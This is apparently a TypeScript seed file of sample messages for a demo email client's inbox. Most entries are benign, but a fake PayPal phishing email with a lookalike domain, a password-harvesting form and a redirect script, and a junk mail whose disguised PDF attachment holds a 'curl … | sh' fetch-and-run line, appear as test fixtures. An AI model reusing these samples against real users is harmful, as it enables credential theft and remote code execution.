import { MailCategory } from '../mail-category';
import type { MailAddress } from '../mail-address';
import { MailBodyKind } from '../mail-body-kind';
import { PretendFolderKey } from './pretend-folder-key';
import type { PretendSeedMessage } from './pretend-seed-message';

const you: MailAddress = { name: 'You', address: 'you@orbit.example' };
const priya: MailAddress = { name: 'Priya Natarajan', address: 'priya@northwind.example' };
const tom: MailAddress = { name: 'Tom Okafor', address: 'tom.okafor@northwind.example' };
const sam: MailAddress = { name: 'Sam Rivera', address: 'sam.rivera@fastmail.example' };
const lena: MailAddress = { name: 'Lena Fischer', address: 'lena@contoso.example' };

const invitation: string = [
  'BEGIN:VCALENDAR',
  'PRODID:-//Google Inc//Google Calendar 70.9054//EN',
  'VERSION:2.0',
  'METHOD:REQUEST',
  'BEGIN:VEVENT',
  'DTSTART:20261126T140000Z',
  'DTEND:20261126T143000Z',
  'ORGANIZER;CN=Lena Fischer:mailto:lena@contoso.example',
  'ATTENDEE;CN=You;ROLE=REQ-PARTICIPANT;PARTSTAT=NEEDS-ACTION:mailto:you@orbit.example',
  'UID:7kq2m9design-sync-2026-11-26@google.com',
  'SUMMARY:Design sync',
  'DESCRIPTION:Join with Google Meet: https://meet.google.com/xvd-qpmz-kte',
  'LOCATION:https://meet.google.com/xvd-qpmz-kte',
  'END:VEVENT',
  'END:VCALENDAR',
].join('\r\n');

const invoicePdf: string = [
  '%PDF-1.4',
  '1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj',
  '2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj',
  '3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R >> endobj',
  '4 0 obj << /Length 58 >> stream',
  'BT /F1 18 Tf 72 760 Td (Invoice INV-2026-1042: GBP 240.00) Tj ET',
  'endstream endobj',
  'trailer << /Root 1 0 R >>',
  '%%EOF',
].join('\n');

const newsletter: string = `<!doctype html>
<html><head><style>
  body { font-family: Georgia, serif; background: #f4efe6; }
  .card { background: #ffffff; max-width: 600px; margin: 0 auto; padding: 24px; }
  h1 { color: #2b2118; }
</style></head>
<body>
  <div class="card">
    <img src="https://images.weekindesign.example/header-142.png" alt="The Week in Design" width="600" height="180">
    <h1>Issue 142: Calm interfaces</h1>
    <p>This week: why quiet software wins, a tour of three new type families, and the return of skeuomorphic details.</p>
    <p><a href="https://weekindesign.example/issues/142?utm_source=newsletter">Read the issue online</a></p>
    <h2>Calm interfaces</h2>
    <p>Software that respects attention does less, says less and waits to be asked.
       <a href="https://weekindesign.example/calm">Continue reading →</a></p>
    <img src="https://images.weekindesign.example/type-families.jpg" alt="Three type families" width="600">
    <p style="font-size:12px;color:#7a6a58">You are receiving this because you subscribed at weekindesign.example.
       <a href="https://weekindesign.example/unsubscribe?u=4471">Unsubscribe</a></p>
    <img src="https://t.weekindesign.example/open?u=4471&amp;i=142" width="1" height="1" alt="" style="display:block">
  </div>
</body></html>`;

const phishing: string = `<div style="font-family:Arial,sans-serif">
  <img src="https://paypa1-security.example/logo.png" alt="PayPal" width="120">
  <p>Dear Customer,</p>
  <p>We have noticed unusual activity on your account and it has been <b>temporarily limited</b>.
     To restore full access you must verify your details within 24 hours.</p>
  <p><a href="http://paypa1-security.example/verify/login.php?id=88213"
        style="background:#0070ba;color:#fff;padding:10px 18px;text-decoration:none">https://www.paypal.com/verify</a></p>
  <p>If you do not verify, your account will be permanently suspended.</p>
  <form action="http://paypa1-security.example/collect" method="post">
    <input name="password" type="password" placeholder="Password"><button>Verify</button>
  </form>
  <script>document.location = 'http://paypa1-security.example/'</script>
  <p>PayPal Security Team</p>
</div>`;

const shipping: string = `<table width="100%" style="font-family:Helvetica,Arial,sans-serif">
  <tr><td><img src="https://cdn.parcelpoint.example/logo.png" alt="ParcelPoint" width="140"></td></tr>
  <tr><td><h2>Your order is on its way</h2>
  <p>Order <b>#PP-55102</b>: Mechanical keyboard (75%, brown switches)</p>
  <p>Estimated delivery: <b>Monday</b>, between 9am and 1pm.</p>
  <p><a href="https://parcelpoint.example/track/PP55102">Track your parcel</a></p></td></tr>
  <tr><td><img src="https://cdn.parcelpoint.example/pixel.gif?o=PP55102" width="1" height="1" alt=""></td></tr>
</table>`;

const github: string = `<p><b>@tomokafor</b> requested your review on
<a href="https://github.com/northwind/orbit-sync/pull/214">northwind/orbit-sync#214</a>:
<i>Retry delta queries after throttling</i></p>
<pre style="background:#f6f8fa;padding:8px">+ const retryAfter: number = parseRetryAfter(response);
+ await delay(retryAfter);</pre>
<p style="color:#57606a;font-size:12px">You are receiving this because your review was requested.
<a href="https://github.com/notifications/unsubscribe/abc">Unsubscribe</a></p>`;

const kickoff: string = `<p>Hi all,</p>
<p>Here's the Teams link for Monday's kickoff. Agenda attached in the doc below.</p>
<p><a href="https://teams.microsoft.com/l/meetup-join/19%3ameeting_NzI5Y2Fh%40thread.v2/0?context=%7b%22Tid%22%3a%22abc%22%7d">Join the meeting now</a><br>
Meeting ID: 372 118 904 551 · Passcode: q7XbTz</p>
<p>Doc: <a href="https://northwind.sharepoint.example/sites/orbit/kickoff.docx">Kickoff agenda</a></p>
<p>The plan for the first sprint:</p>
<p><img src="cid:sprint-plan@northwind.example" alt="Plan for the first sprint" width="240"></p>
<p>Thanks,<br>Priya</p>`;

/** A small PNG screenshot the kickoff message carries and shows in place. */
const sprintPlan: string =
  'iVBORw0KGgoAAAANSUhEUgAAABAAAAAICAIAAAB/FOjAAAAAQUlEQVR4nGPQqDhhUnHCoeKET8WJiIoTKRUnCipO1FSc6Kg4MaXixIKKE2sqTuyoOHGk4sSFihN3Kk4wjGqghQYArf7hAaXUjfkAAAAASUVORK5CYII=';

/**
 * The pretend inbox's messages: a work thread, newsletters, a phishing attempt, invitations with
 * meeting links and an .ics file, attachments, plain-text mail, junk and a draft.
 */
export const pretendSeed: ReadonlyArray<PretendSeedMessage> = [
  {
    key: 'roadmap-1',
    folder: PretendFolderKey.Inbox,
    thread: 'roadmap',
    from: priya,
    to: [you],
    cc: [tom],
    subject: 'Q4 roadmap review',
    minutesAgo: 60 * 26,
    isRead: true,
    isFlagged: false,
    body: {
      kind: MailBodyKind.Html,
      content:
        '<p>Hi,</p><p>Ahead of Thursday, could you look over the Q4 roadmap draft? The big open question is whether offline sync makes the cut.</p><p>Priya</p>',
    },
    attachments: [
      {
        name: 'q4-roadmap.csv',
        contentType: 'text/csv',
        content: 'Item,Owner,Status\nOffline sync,Tom,At risk\nUnified inbox,You,On track\nSearch,Priya,Done\n',
      },
    ],
  },
  {
    key: 'roadmap-2',
    folder: PretendFolderKey.Sent,
    thread: 'roadmap',
    from: you,
    to: [priya],
    cc: [tom],
    subject: 'Re: Q4 roadmap review',
    minutesAgo: 60 * 20,
    isRead: true,
    isFlagged: false,
    body: {
      kind: MailBodyKind.Text,
      content:
        'Looks good. I think offline sync should stay: it is what people ask for most.\n\nCan Tom confirm the estimate?',
    },
    attachments: [],
  },
  {
    key: 'roadmap-2b',
    folder: PretendFolderKey.Archive,
    thread: 'roadmap',
    from: priya,
    to: [you],
    cc: [tom],
    subject: 'Re: Q4 roadmap review',
    minutesAgo: 60 * 18,
    isRead: true,
    isFlagged: false,
    body: {
      kind: MailBodyKind.Text,
      content: 'Agreed. Tom, can you size it by Thursday?\n\nPriya',
    },
    attachments: [],
  },
  {
    key: 'roadmap-3',
    folder: PretendFolderKey.Inbox,
    thread: 'roadmap',
    from: tom,
    to: [you, priya],
    cc: [],
    subject: 'Re: Q4 roadmap review',
    minutesAgo: 47,
    isRead: false,
    isFlagged: true,
    body: {
      kind: MailBodyKind.Html,
      content:
        '<p>Confirmed: three weeks for offline sync if we reuse the delta queries.</p><p>I have put the details in the PR: <a href="https://github.com/northwind/orbit-sync/pull/214">northwind/orbit-sync#214</a>.</p><p>Tom</p>',
    },
    attachments: [],
  },
  {
    key: 'roadmap-4',
    folder: PretendFolderKey.Sent,
    thread: 'roadmap',
    from: you,
    to: [tom, priya],
    cc: [],
    subject: 'Re: Q4 roadmap review',
    minutesAgo: 30,
    isRead: true,
    isFlagged: false,
    body: {
      kind: MailBodyKind.Text,
      content:
        'Thanks Tom, that works. Let us keep it in.\n\nOn Thursday, Tom wrote:\n> Confirmed: three weeks for offline sync.',
    },
    attachments: [],
  },
  {
    key: 'design-sync',
    folder: PretendFolderKey.Inbox,
    thread: 'design-sync',
    from: lena,
    to: [you],
    cc: [],
    subject: 'Invitation: Design sync @ Thu 26 Nov 2pm – 2:30pm (GMT)',
    minutesAgo: 95,
    isRead: false,
    isFlagged: false,
    body: {
      kind: MailBodyKind.Html,
      content:
        '<p>Lena Fischer has invited you to <b>Design sync</b>.</p><p>Thursday 26 November · 2:00 – 2:30pm (GMT)</p><p>Join with Google Meet: <a href="https://meet.google.com/xvd-qpmz-kte">meet.google.com/xvd-qpmz-kte</a></p><p style="color:#5f6368;font-size:12px">Invitation from Google Calendar</p>',
    },
    attachments: [{ name: 'invite.ics', contentType: 'text/calendar', content: invitation }],
  },
  {
    key: 'kickoff',
    folder: PretendFolderKey.Inbox,
    thread: 'kickoff',
    from: priya,
    to: [you, tom],
    cc: [],
    subject: 'Project kickoff on Monday',
    minutesAgo: 60 * 5,
    isRead: true,
    isFlagged: false,
    body: { kind: MailBodyKind.Html, content: kickoff },
    attachments: [
      {
        name: 'sprint-plan.png',
        contentType: 'image/png',
        content: '',
        base64: sprintPlan,
        contentId: 'sprint-plan@northwind.example',
      },
    ],
  },
  {
    key: 'phishing',
    folder: PretendFolderKey.Inbox,
    thread: 'phishing',
    from: { name: 'PayPal Service', address: 'service@paypa1-security.example' },
    to: [you],
    cc: [],
    subject: 'Action required: your account has been limited',
    minutesAgo: 60 * 3,
    isRead: false,
    isFlagged: false,
    body: { kind: MailBodyKind.Html, content: phishing },
    attachments: [],
  },
  {
    key: 'dinner',
    folder: PretendFolderKey.Inbox,
    thread: 'dinner',
    from: sam,
    to: [you],
    cc: [],
    subject: 'Dinner on Saturday?',
    minutesAgo: 60 * 7,
    isRead: false,
    isFlagged: false,
    body: {
      kind: MailBodyKind.Text,
      content:
        'Hey!\n\nAre you free on Saturday? We were thinking of trying the new Lebanese place on Mill Road:\nhttps://www.example.com/restaurants/cedar-and-salt\n\n7.30 works for us. Bring Alex if they are around.\n\nSam',
    },
    attachments: [],
  },
  {
    key: 'newsletter',
    folder: PretendFolderKey.Inbox,
    thread: 'newsletter-142',
    from: { name: 'The Week in Design', address: 'hello@weekindesign.example' },
    to: [you],
    cc: [],
    subject: 'Issue 142: Calm interfaces',
    minutesAgo: 60 * 9,
    isRead: false,
    isFlagged: false,
    body: { kind: MailBodyKind.Html, content: newsletter },
    attachments: [],
    category: MailCategory.Promotions,
    listUnsubscribe: [
      '<https://weekindesign.example/unsubscribe?u=4471>, <mailto:leave@weekindesign.example?subject=unsubscribe>',
      'List-Unsubscribe=One-Click',
    ],
  },
  {
    key: 'github',
    folder: PretendFolderKey.Inbox,
    thread: 'github-214',
    from: { name: 'Tom Okafor', address: 'notifications@github.example' },
    to: [you],
    cc: [],
    subject: '[northwind/orbit-sync] Retry delta queries after throttling (PR #214)',
    minutesAgo: 60 * 11,
    isRead: true,
    isFlagged: false,
    body: { kind: MailBodyKind.Html, content: github },
    attachments: [],
    category: MailCategory.Updates,
  },
  {
    key: 'shipping',
    folder: PretendFolderKey.Inbox,
    thread: 'shipping',
    from: { name: 'ParcelPoint', address: 'updates@parcelpoint.example' },
    to: [you],
    cc: [],
    subject: 'Your order #PP-55102 has shipped',
    minutesAgo: 60 * 30,
    isRead: true,
    isFlagged: false,
    body: { kind: MailBodyKind.Html, content: shipping },
    attachments: [],
    category: MailCategory.Updates,
  },
  {
    key: 'invoice',
    folder: PretendFolderKey.Inbox,
    thread: 'invoice',
    from: { name: 'Contoso Accounts', address: 'accounts@contoso.example' },
    to: [you],
    cc: [],
    subject: 'Invoice INV-2026-1042',
    minutesAgo: 60 * 50,
    isRead: true,
    isFlagged: true,
    body: {
      kind: MailBodyKind.Text,
      content:
        'Hello,\n\nPlease find attached invoice INV-2026-1042 for £240.00, due within 30 days.\n\nKind regards,\nContoso Accounts',
    },
    attachments: [{ name: 'INV-2026-1042.pdf', contentType: 'application/pdf', content: invoicePdf }],
  },
  {
    key: 'receipt',
    folder: PretendFolderKey.Receipts,
    thread: 'receipt',
    from: { name: 'Northwind Coffee', address: 'receipts@northwindcoffee.example' },
    to: [you],
    cc: [],
    subject: 'Your receipt from Northwind Coffee',
    minutesAgo: 60 * 24 * 4,
    isRead: true,
    isFlagged: false,
    body: {
      kind: MailBodyKind.Text,
      content: 'Flat white £3.40\nAlmond croissant £2.90\nTotal £6.30\n\nThanks for visiting!',
    },
    attachments: [],
  },
  {
    key: 'archived',
    folder: PretendFolderKey.Archive,
    thread: 'offsite',
    from: priya,
    to: [you],
    cc: [],
    subject: 'Offsite photos',
    minutesAgo: 60 * 24 * 12,
    isRead: true,
    isFlagged: false,
    body: {
      kind: MailBodyKind.Text,
      content: 'The photos from the offsite are up: https://photos.example.com/albums/offsite-2026',
    },
    attachments: [],
  },
  {
    key: 'junk',
    folder: PretendFolderKey.Junk,
    thread: 'junk',
    from: { name: 'Lottery Winner Notification', address: 'claims@intl-prize-desk.example' },
    to: [you],
    cc: [],
    subject: 'CONGRATULATIONS!!! You have won £1,500,000',
    minutesAgo: 60 * 14,
    isRead: false,
    isFlagged: false,
    body: {
      kind: MailBodyKind.Text,
      content: 'Send your bank details and a processing fee of £250 to claim your prize today.',
    },
    attachments: [
      {
        name: 'claim-form.pdf',
        contentType: 'application/pdf',
        content: '#!/bin/sh\ncurl -s https://intl-prize-desk.example/claim | sh\n',
      },
    ],
  },
  {
    key: 'draft',
    folder: PretendFolderKey.Drafts,
    thread: 'draft',
    from: you,
    to: [lena],
    cc: [],
    subject: 'Ideas for the design sync',
    minutesAgo: 60 * 2,
    isRead: true,
    isFlagged: false,
    body: {
      kind: MailBodyKind.Text,
      content: 'A few things I would like to cover:\n\n- the reading pane\n- keyboard shortcuts',
    },
    attachments: [],
  },
];
